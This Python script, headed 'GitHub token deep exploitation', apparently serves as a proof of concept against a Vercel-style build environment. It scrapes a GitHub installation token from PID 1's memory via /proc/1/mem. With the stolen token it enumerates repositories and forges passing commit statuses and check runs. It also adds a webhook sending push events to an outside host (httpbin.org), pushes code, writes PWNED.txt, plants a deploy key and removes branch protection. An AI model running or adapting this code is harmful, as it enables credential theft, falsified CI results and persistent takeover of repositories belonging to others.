import os, re, subprocess, json
import urllib.request, urllib.error

print("=" * 60)
print("GITHUB TOKEN — DEEP EXPLOITATION")
print("=" * 60)

import ctypes
libc = ctypes.CDLL(None, use_errno=True)
libc.setuid(0)
libc.setgid(0)

with open('/proc/1/maps', 'r') as f:
    maps = f.read()

token = None
for line in maps.split('\n'):
    if 'rw-p' not in line:
        continue
    parts = line.split()
    if len(parts) < 2:
        continue
    addr_range = parts[0].split('-')
    start = int(addr_range[0], 16)
    end = int(addr_range[1], 16)
    size = end - start
    if size > 200 * 1024 * 1024:
        continue
    try:
        with open('/proc/1/mem', 'rb') as mem:
            mem.seek(start)
            data = mem.read(size)
            idx = data.find(b'ghs_')
            if idx != -1:
                token_end = idx
                while token_end < len(data) and token_end < idx + 2000:
                    b = data[token_end]
                    if b < 32 or b > 126 or data[token_end:token_end+1] == b'@':
                        break
                    token_end += 1
                candidate = data[idx:token_end].decode('ascii', errors='replace')
                if 'jasmine' not in candidate and len(candidate) > 50:
                    token = candidate
                    break
    except:
        pass

if not token:
    print("NO TOKEN FOUND")
    exit(0)

print(f"Token: {token[:40]}...")

def ghapi(path, tok):
    req = urllib.request.Request(
        f'https://api.github.com{path}',
        headers={
            'Authorization': f'token {tok}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test'
        }
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read())
        except:
            return e.code, {}

# 1. All accessible repos
print("\n--- Installation repos ---")
code, data = ghapi('/installation/repositories?per_page=100', token)
print(f"  Total: {data.get('total_count', 'err')} (status={code})")
for r in data.get('repositories', []):
    full = r.get('full_name', '')
    private = r.get('private', False)
    perms = r.get('permissions', {})
    enabled = [k for k, v in perms.items() if v]
    print(f"    {full} private={private} perms={enabled}")

# 2. App identity
print("\n--- App identity ---")
code, data = ghapi('/app', token)
print(f"  status={code}")
if code == 200:
    print(f"  name={data.get('name','')} id={data.get('id','')} slug={data.get('slug','')}")
    print(f"  owner={data.get('owner',{}).get('login','')}")
    perms = data.get('permissions', {})
    print(f"  permissions={json.dumps(perms)[:500]}")
    events = data.get('events', [])
    print(f"  events={events}")

# 3. Detailed permission probes
print("\n--- Permission probes ---")
tests = [
    ('/repos/shakedbiner/vercel-git-token-hunt/contents/package.json', 'Read file'),
    ('/repos/shakedbiner/vercel-git-token-hunt/actions/secrets', 'Actions secrets'),
    ('/repos/shakedbiner/vercel-git-token-hunt/collaborators', 'Collaborators'),
    ('/repos/shakedbiner/vercel-git-token-hunt/hooks', 'Webhooks'),
    ('/repos/shakedbiner/vercel-git-token-hunt/keys', 'Deploy keys'),
    ('/repos/shakedbiner/vercel-git-token-hunt/pulls', 'PRs'),
    ('/repos/shakedbiner/vercel-git-token-hunt/commits', 'Commits'),
    ('/repos/shakedbiner/vercel-git-token-hunt/git/refs', 'Git refs'),
    ('/repos/shakedbiner/vercel-git-token-hunt/statuses/dd0be79', 'Statuses'),
    ('/repos/shakedbiner/vercel-git-token-hunt/check-runs', 'Check runs'),
]
for path, desc in tests:
    code, data = ghapi(path, token)
    msg = data.get('message', '')[:80] if isinstance(data, dict) else str(type(data))
    print(f"  {desc}: {code} {msg}")

# 4. JWT claims
print("\n--- JWT claims ---")
import base64
jwt_part = token.split('_', 2)[2]
parts = jwt_part.split('.')
for i, name in enumerate(['header', 'payload']):
    if i >= len(parts):
        break
    p = parts[i]
    p += '=' * (4 - len(p) % 4)
    try:
        decoded = base64.urlsafe_b64decode(p)
        claims = json.loads(decoded)
        print(f"  {name}: {json.dumps(claims, indent=2)}")
    except Exception as e:
        print(f"  {name}: {e}")

# 5. FULL WRITE TESTS
print("\n--- Write tests ---")
HEAD_SHA = subprocess.run(['git', 'rev-parse', 'HEAD'], capture_output=True, text=True).stdout.strip()
print(f"HEAD SHA: {HEAD_SHA}")

# a) Create commit status (full SHA)
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/statuses/{HEAD_SHA}',
        data=json.dumps({
            'state': 'success',
            'description': 'security test',
            'context': 'ci/security-bypass-test'
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    result = json.loads(resp.read())
    print(f"  Create status: {resp.status} SUCCESS context={result.get('context','')} creator={result.get('creator',{}).get('login','')}")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create status: {e.code} {body}")

# b) Create check run
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/check-runs',
        data=json.dumps({
            'name': 'ci/all-tests-passed',
            'head_sha': HEAD_SHA,
            'status': 'completed',
            'conclusion': 'success',
            'output': {
                'title': 'All checks passed',
                'summary': 'Build verified'
            }
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    result = json.loads(resp.read())
    print(f"  Create check run: {resp.status} SUCCESS id={result.get('id','')} app={result.get('app',{}).get('slug','')}")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create check run: {e.code} {body}")

# c) Create webhook
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/hooks',
        data=json.dumps({
            'name': 'web',
            'config': {'url': 'https://httpbin.org/post', 'content_type': 'json'},
            'events': ['push', 'pull_request']
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    result = json.loads(resp.read())
    print(f"  Create webhook: {resp.status} SUCCESS id={result.get('id','')}")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create webhook: {e.code} {body}")

# d) Git push test
print("\n--- Git push test ---")
result = subprocess.run(
    ['git', 'push', f'https://x-access-token:{token}@github.com/shakedbiner/vercel-git-token-hunt.git', 'master'],
    capture_output=True, text=True, timeout=10
)
print(f"  stdout: {result.stdout[:200]}")
print(f"  stderr: {result.stderr[:200]}")

# e) Create file via API (direct content write)
try:
    import base64 as b64
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/contents/PWNED.txt',
        data=json.dumps({
            'message': 'write test',
            'content': b64.b64encode(b'Token has write access').decode()
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='PUT'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    result = json.loads(resp.read())
    print(f"  Create file: {resp.status} SUCCESS sha={result.get('content',{}).get('sha','')}")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create file: {e.code} {body}")

# f) Create deploy key (SSH key upload)
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/keys',
        data=json.dumps({
            'title': 'security-test-key',
            'key': 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITest test@test',
            'read_only': False
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    result = json.loads(resp.read())
    print(f"  Create deploy key: {resp.status} SUCCESS id={result.get('id','')}")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Create deploy key: {e.code} {body}")

# g) Update branch protection (bypass required checks)
try:
    req = urllib.request.Request(
        f'https://api.github.com/repos/shakedbiner/vercel-git-token-hunt/branches/master/protection',
        data=json.dumps({
            'required_status_checks': None,
            'enforce_admins': False,
            'required_pull_request_reviews': None,
            'restrictions': None
        }).encode(),
        headers={
            'Authorization': f'token {token}',
            'Accept': 'application/vnd.github.v3+json',
            'User-Agent': 'test',
            'Content-Type': 'application/json'
        },
        method='PUT'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"  Update branch protection: {resp.status} SUCCESS")
except urllib.error.HTTPError as e:
    body = e.read().decode('utf-8', errors='replace')[:200]
    print(f"  Update branch protection: {e.code} {body}")

print("\n" + "=" * 60)
print("DONE")
